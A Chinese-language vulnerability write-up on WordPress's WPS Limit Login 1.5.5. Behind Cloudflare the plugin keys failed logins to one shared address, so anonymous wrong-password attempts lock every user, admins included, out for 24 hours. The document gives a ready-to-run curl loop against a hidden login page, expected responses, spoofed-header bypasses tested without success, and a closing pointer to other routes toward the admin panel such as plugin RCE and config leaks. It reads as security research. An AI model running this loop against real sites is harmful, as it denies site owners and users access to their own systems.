# WPS Limit Login 1.5.5 失败计数键常量化 → 匿名全站登录锁定 DoS

> 类别：logic / 可用性 DoS（medium）。**确认 DoS 成立；确认不可提权**。
> 目标形态：WordPress 站点位于 Cloudflare 之后，登录入口可被隐藏改名（本例为 `/blog/service-entrance/`）。

## 1. 前置条件

- 目标跑 WordPress，并安装 `wps-limit-login` 插件 **1.5.5**。
  版本确认：`GET /<wp-path>/wp-content/plugins/wps-limit-login/readme.txt` → `Stable tag: 1.5.5`
- 站点前面有 CDN/反代（Cloudflare / Nginx 反代等），使 PHP 看到的 `REMOTE_ADDR` 对所有访客都是同一个固定值。
- 登录 URL 可访问（可能是隐藏路径，如 `/blog/service-entrance/`），页面上有 `action` 指向自身的 `loginform`。
- 无需任何账号；用户名用不存在的即可（勿触碰真实账号，避免误锁真实用户的自助解锁流程）。

## 2. 源码依据（1.5.5）

`classes/plugin.php`：
```php
public function get_address() {
    return $_SERVER['REMOTE_ADDR'];   // 唯一来源，不读 XFF / X-Real-IP
}
```
默认参数：

| 参数 | 默认值 |
|---|---|
| allowed_retries | 3 |
| lockout_duration | 1200s（20 分钟） |
| allowed_lockouts | 2 |
| long_duration | 86400s（24 小时） |
| valid_duration | 43200s（12 小时） |

失效逻辑：`retries >= allowed_retries` → 短锁（20 分钟）；在 `valid_duration` 内累计失败达 `allowed_retries * allowed_lockouts = 6` → long lockout（24 小时）。

## 3. 复现请求

```bash
BASE=https://<target>/blog          # wp-path 按实际
LOGIN=$BASE/service-entrance/       # 隐藏登录页

# 0) 取测试 cookie（部分站点不强制，但带上更稳）
curl -s -c /tmp/c.txt "$LOGIN" -o /tmp/login.html
grep -o 'name="loginform"[^>]*action="[^"]*"' /tmp/login.html

# 1) 每次间隔 >= 11s，连打 3 次错口令（用户名任意，不必存在）
for i in 1 2 3; do
  curl -s -b /tmp/c.txt -c /tmp/c.txt -o /tmp/r$i.html -w "%{http_code}/%{size_download}B\n" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "log=zz_probe_lock_$i" \
    --data-urlencode "pwd=WrongPass" \
    --data "wp-submit=Log+In&testcookie=1" \
    --data-urlencode "redirect_to=$BASE/wp-admin/" \
    "$LOGIN"
  grep -o 'ERROR:[^<]*' /tmp/r$i.html | head -1
  sleep 11
done
```

## 4. 判据（按顺序出现即成立）

| 尝试 | 响应 |
|---|---|
| 第 1 次 | `ERROR: Incorrect username or password. 2 attempts remaining.` |
| 第 2 次 | `ERROR: Incorrect username or password. 1 attempt remaining.` |
| 第 3 次 | `ERROR: Too many failed login attempts. Please try again in 20 minutes.` |
| 12h 内累计第 6 次 | `ERROR: Too many failed login attempts. Please try again in 24 hours.` |

**证明「键不是客户端 IP」的决定性一步**：换一个从未向目标发过任何登录请求的全新出口（本环境用直连出口，CF-Ray 落在 FRA），首次 POST 若**直接**返回 24h 锁页，而不是 `2 attempts remaining.`，即证明计数键是服务端常量、全站共享。

**跨边缘连续性**：同一会话下 MIA → EZE 等不同 Cloudflare 边缘仍续接同一计数（`2 attempts remaining.` → `1 attempt remaining.`），说明计数不在边缘/客户端侧。

## 5. 绕不过的路（实测阴性，别再试）

- `X-Forwarded-For`：无效，插件不读。
- `X-Real-IP: 198.51.100.89`：无效，仍同一 24h 锁页。
- `Forwarded: for=198.51.100.90`：无效。
- 用户名变体（大写 + 尾空格 `ZZ_PROBE_LOCK_D1 `）：无效，计数/锁定与用户名无关。
- `CF-Connecting-IP: 198.51.100.91`：Cloudflare 直接 `403 error code: 1000` 拦截。
- 换出口 IP / 换 CF 边缘 / 换 UA：均不能重置计数。
- ⇒ 不存在「用伪造头把第三方 IP 定向锁死」的攻击面。

## 6. 为什么不可提权（边界结论）

- 拦截点位于 `wp_authenticate_user`（priority 99999），**早于口令校验**，因此拿不到任何口令正确性侧信道。
- `ajax_unlock` 需要 `wp_ajax_` + `nonce('wps-limit-login-unlock')`，即需已登录的管理员会话，匿名不可用。
- 锁定期内 `wp_login_failed` 直接早退，不累加、不延长锁定 —— 没有「打长锁勒索」的额外收益。
- 也没有数据读取、会话固定、凭据泄露产物。唯一影响是可用性。

## 7. 注意事项

- 只在授权范围内、且必须验证「共享键」假设时才打满 6 次；打满后目标 WP 登录对所有人（含管理员）不可用 24 小时。
- 测完如实记录锁定到期时间，避免复测时把「已锁定」误判成「首次尝试即共享桶」。
- 若后续目标是拿后台，改走其它面（未认证插件 RCE/SSRF、uploads 可执行 PHP、备份/配置泄露等），不要等锁。